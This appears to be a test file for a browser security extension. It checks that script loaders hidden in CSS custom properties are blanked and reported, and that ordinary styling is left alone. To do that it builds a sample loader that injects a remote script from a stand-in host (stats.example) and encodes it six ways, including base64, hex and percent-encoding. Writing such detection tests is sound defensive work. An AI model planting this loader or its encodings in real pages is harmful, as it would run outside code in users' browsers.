/* WardenOne — Copyright (C) 2026 iri; GPL-3.0-or-later. See LICENSE. */
/* A script a page keeps inside its styling is never handed back to the page; ordinary styling is. */
'use strict';

const assert = require('assert');
const fs = require('fs');
const path = require('path');
const vm = require('vm');

const SRC = fs.readFileSync(require('./lib/layout.js').layoutPath(path.resolve(__dirname, '..'), 'src', 'content.js'), 'utf8');
const from = SRC.indexOf('/* HIDDEN-STYLE-BEGIN */'), to = SRC.indexOf('/* HIDDEN-STYLE-END */');
assert(from > 0 && to > from, 'the guard is marked');
assert(to < SRC.indexOf('const __woStartRuntime='), 'and set when the engine loads, not once settings arrive: the page unpacks these in its first lines');

function page(settings) {
  const logs = [];
  const values = {};
  class CSSStyleDeclaration { getPropertyValue(name) { return name in values ? values[name] : ''; } }
  const box = { CSSStyleDeclaration, Map, String, parseInt, decodeURIComponent, atob: (s) => Buffer.from(s, 'base64').toString('latin1'),
    __woConfigStore: Object.assign({ enabled: true, xssBehaviorGuard: true }, settings), __woHiddenStyle: { host: null, report: null } };
  const report = (host) => logs.push({ type: 'blocked_hidden_script', detail: { matched: host, place: 'style' } });
  if (!settings || !settings.late) box.__woHiddenStyle.report = report;
  vm.runInNewContext(SRC.slice(from, to), box);
  const style = new CSSStyleDeclaration();
  return { logs, box, report, read(value, name = '--x') { values[name] = value; return style.getPropertyValue(name); }, style };
}

const b64 = (s) => Buffer.from(s, 'latin1').toString('base64');
const loader = "(function () { try { var s = document.createElement('script'); s.src = window.atob('" + b64('//stats.example/w/1.js')
  + "'); s.async = true; (document.head || document.documentElement).appendChild(s); } catch (e) {} })();";

{
  const p = page();
  const shapes = { scrambled: '"' + b64(loader) + '"', 'web safe': b64(loader).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, ''),
    hex: Buffer.from(loader).toString('hex'), percent: encodeURIComponent(loader), plain: loader, wrapped: "'" + b64(loader).replace(/(.{76})/g, '$1\n') + "'" };
  for (const [name, value] of Object.entries(shapes)) {
    assert.strictEqual(p.read(value), '', name + ' code is held back');
    assert.strictEqual(p.read(value, 'content'), '', name + ' code in a content value too');
  }
  assert.strictEqual(p.logs.length, 1, 'one notice a page');
  assert.deepStrictEqual(JSON.parse(JSON.stringify(p.logs[0])), { type: 'blocked_hidden_script', detail: { matched: 'stats.example', place: 'style' } },
    'naming the address it wanted, never the code');
}

{
  const p = page();
  const svg = "url(\"data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3Cscript%3Edocument.createElement('a')%3C/script%3E%3C/svg%3E" + ' '.repeat(80) + '")';
  const ordinary = {
    color: '#9d54c9', gradient: 'linear-gradient(135deg, ' + Array.from({ length: 20 }, (_, i) => 'rgba(1,2,3,.' + i + ')').join(', ') + ')',
    image: 'url(data:image/png;base64,' + b64('x'.repeat(4000)) + ')', svg, font: '"Quicksand", "Nunito", -apple-system, "Segoe UI", system-ui, sans-serif, ' + '"Another Font", '.repeat(12),
    shadow: '0 1px 2px rgba(0,0,0,.1), '.repeat(20), 'plain base64 data': b64('just some settings, '.repeat(30)), 'a long number': '1234567890'.repeat(20),
    json: '{"window":{"width":1200},"document":"wide","breakpoints":["sm","md"]}'.repeat(4), 'broken percent': '%zz document window '.repeat(10),
    prose: 'Read this document in a new window or fetch the import guide later. '.repeat(4), 'grid areas': '"header header" "side main" '.repeat(10),
  };
  for (const [name, value] of Object.entries(ordinary)) assert.strictEqual(p.read(value), value, name + ' is untouched');
  assert.strictEqual(p.logs.length, 0, 'and nothing is reported');
}

{
  const p = page({ late: true });
  assert.strictEqual(p.read(b64(loader)), '', 'held back before settings arrive');
  assert.strictEqual(p.logs.length, 0);
  assert.strictEqual(p.box.__woHiddenStyle.host, 'stats.example', 'and remembered');
  assert(/__woHiddenStyle\.report=host=>log\("blocked_hidden_script",\{matched:host,place:"style"\}\);\s*null!==__woHiddenStyle\.host&&__woHiddenStyle\.report\(__woHiddenStyle\.host\);/.test(SRC), 'then reported once there is a log');
}
assert(/woOn\(document,"wo-hidden-style-early-off",\(\)=>\{\s*__woConfigStore\.__configReady\|\|!__woFpEarly\(\)\|\|\(__woConfigStore\.xssBehaviorGuard=!1\)/.test(SRC), 'switched off, it stands aside before the page runs, and a page cannot ask for that');
for (const settings of [{ xssBehaviorGuard: false }, { enabled: false }]) {
  const p = page(settings), value = b64(loader);
  assert.strictEqual(p.read(value), value, 'switched off, it stands aside');
  assert.strictEqual(p.logs.length, 0);
}
{
  const p = page(), value = b64(loader);
  assert.strictEqual(p.read(value), '');
  p.box.__woConfigStore.xssBehaviorGuard = false;
  assert.strictEqual(p.read(value), value, 'and follows the switch without a reload');
  assert.throws(() => p.style.getPropertyValue.call({}, Symbol('x')).length.x.y, 'a native error still reaches the page');
}
assert(fs.readFileSync(require('./lib/layout.js').layoutPath(path.resolve(__dirname, '..'), 'content.min.js'), 'utf8').includes('blocked_hidden_script'), 'the shipped engine carries it');
console.log('hidden style scripts: held back in 6 disguises, 12 kinds of ordinary styling untouched');
